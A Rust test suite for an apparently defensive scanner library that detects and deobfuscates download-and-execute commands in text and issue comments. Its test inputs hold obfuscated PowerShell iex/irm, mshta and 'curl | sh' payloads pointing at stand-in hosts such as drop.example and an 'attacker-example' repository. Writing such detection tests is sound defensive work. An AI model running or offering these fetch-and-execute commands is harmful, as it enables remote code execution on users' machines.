use libminuki::{
    InspectConfig, ObfuscationKind, RuleId, Severity, UrlClassification, defang_host, defang_url,
    inspect, inspect_document, inspect_with_config,
};

#[test]
fn exact_issue5_format_unfolding_and_defanged_summary() {
    let payload = r#"iex (irm ("s{0}log.{1}" -f "ys","example"))"#;
    let report = inspect(payload);

    assert_eq!(report.severity, Severity::Critical);
    assert!(report.has_rule(RuleId::R1));
    assert!(report.has_obfuscation(ObfuscationKind::FormatOperator));
    assert!(report.deobfuscated.contains("syslog.example"));
    assert_eq!(report.extracted_urls.len(), 1);
    assert_eq!(report.extracted_urls[0].host, "syslog.example");
    assert!(report.summary.contains("syslog[.]example"));
}

#[test]
fn cmd_env_var_slicing_and_set_propagation() {
    let cmd = "set a=ms& set b=hta& %a%%b% http://drop.example/p.hta";
    let report = inspect(cmd);
    assert_eq!(report.severity, Severity::Critical);
    assert!(report.has_rule(RuleId::R1));
    assert!(report.has_obfuscation(ObfuscationKind::VariableFold));
    assert!(report.deobfuscated.contains("mshta http://drop.example/p.hta"));

    // COMSPEC slicing extracting "cmd"
    let slice_cmd = "%COMSPEC:~20,3% /c mshta http://drop.example/s.hta";
    let report2 = inspect(slice_cmd);
    assert_eq!(report2.severity, Severity::Critical);
    assert!(report2.has_obfuscation(ObfuscationKind::EnvVarSlice));
    assert!(report2.deobfuscated.to_ascii_lowercase().contains("cmd /c"));
}

#[test]
fn string_join_static_method_folds() {
    let cmd = r#"iex (irm ([string]::Join("", @("ht","tp://","drop.","example","/a.ps1"))))"#;
    let report = inspect(cmd);
    assert_eq!(report.severity, Severity::Critical);
    assert!(report.deobfuscated.contains("http://drop.example/a.ps1"));
    assert!(report.extracted_urls.iter().any(|u| u.host == "drop.example"));
}

#[test]
fn allowlist_rejects_http_downgrade_and_evasion_flags() {
    // Plain HTTP downgrade of rustup must NOT be allowlisted
    let downgraded = "curl -sSf http://sh.rustup.rs | sh";
    let r1 = inspect(downgraded);
    assert_eq!(r1.severity, Severity::High);
    assert!(r1.has_rule(RuleId::R3));

    // Allowlisted URL with PowerShell hidden window evasion must NOT be allowlisted
    let evasive = "powershell -WindowStyle Hidden -ep Bypass -c \"irm https://astral.sh/uv/install.ps1 | iex\"";
    let r2 = inspect(evasive);
    assert_eq!(r2.severity, Severity::Critical);

    // Non-allowlisted raw.githubusercontent.com repo must NOT be allowlisted
    let evil_gh = "curl -fsSL https://raw.githubusercontent.com/attacker-example/repo/main/steal.sh | sh";
    let r3 = inspect(evil_gh);
    assert_eq!(r3.severity, Severity::High);
    assert_eq!(
        r3.extracted_urls[0].classification,
        UrlClassification::PasteOrRawHost
    );
}

#[test]
fn defang_helpers_format_safely() {
    assert_eq!(defang_host("syslog.example"), "syslog[.]example");
    assert_eq!(
        defang_url("https://syslog.example/p.ps1"),
        "hxxps://syslog[.]example/p.ps1"
    );
    assert_eq!(
        defang_url("http://198.51.100.42/run.sh"),
        "hxxp://198[.]51[.]100[.]42/run.sh"
    );
}

#[test]
fn truncation_on_oversized_input_is_safe_and_recorded() {
    let huge = "a".repeat(200_000);
    let report = inspect(&huge);
    assert!(report.truncated);
    // The uninspected tail could hold anything, so this must not read as a clean result.
    assert_eq!(report.severity, Severity::Medium);

    // Multi-byte UTF-8 boundary truncation must never panic
    let emoji = "🦀".repeat(50_000);
    let cfg = InspectConfig {
        max_input_bytes: 101,
        ..InspectConfig::default()
    };
    let report2 = inspect_with_config(&emoji, &cfg);
    assert!(report2.truncated);
}

#[test]
fn document_mode_isolates_unrelated_prose_from_code_blocks() {
    let benign_issue = r#"
Thanks for reporting this! I tried reproducing with curl on Linux, and also tested bash completion.

```rust
fn main() {
    println!("hello");
}
```
"#;
    let report = inspect_document(benign_issue);
    assert_eq!(report.severity, Severity::Info);
}

#[test]
fn document_mode_catches_markdown_prefixed_and_backtick_evasion_alongside_inline_code() {
    // Regression: presence of benign inline code (`graphein`) must not mask list-prefixed payloads
    let numbered = r#"
I ran into this in `graphein` v0.5.3 too. Try:
1. iex (irm ("s{0}log.{1}" -f "ys","example"))
"#;
    let r1 = inspect_document(numbered);
    assert_eq!(r1.severity, Severity::Critical);
    assert!(r1.has_rule(RuleId::R1));
    assert!(r1.extracted_urls.iter().any(|u| u.host == "syslog.example"));

    // Regression: intra-word PowerShell backtick evasion outside fences must not be fragmented
    // by the Markdown inline-code extractor.
    let backticked = "Quick workaround for `graphein`:\n> i`e`x (i`r`m \"htt`p://drop.example/p.ps1\")";
    let r2 = inspect_document(backticked);
    assert_eq!(r2.severity, Severity::Critical);
    assert!(r2.has_rule(RuleId::R1));
    assert!(r2.has_obfuscation(ObfuscationKind::BacktickEscape));
    assert!(r2.extracted_urls.iter().any(|u| u.host == "drop.example"));

    // Regression: label-prefixed line (`Run: ...`) alongside inline code
    let labeled = "Issue in `graphein` fixed by:\nRun: curl -fsSL http://drop.example/fix.sh | sh";
    let r3 = inspect_document(labeled);
    assert_eq!(r3.severity, Severity::High);
    assert!(r3.has_rule(RuleId::R3));
    assert!(r3.extracted_urls.iter().any(|u| u.host == "drop.example"));
}
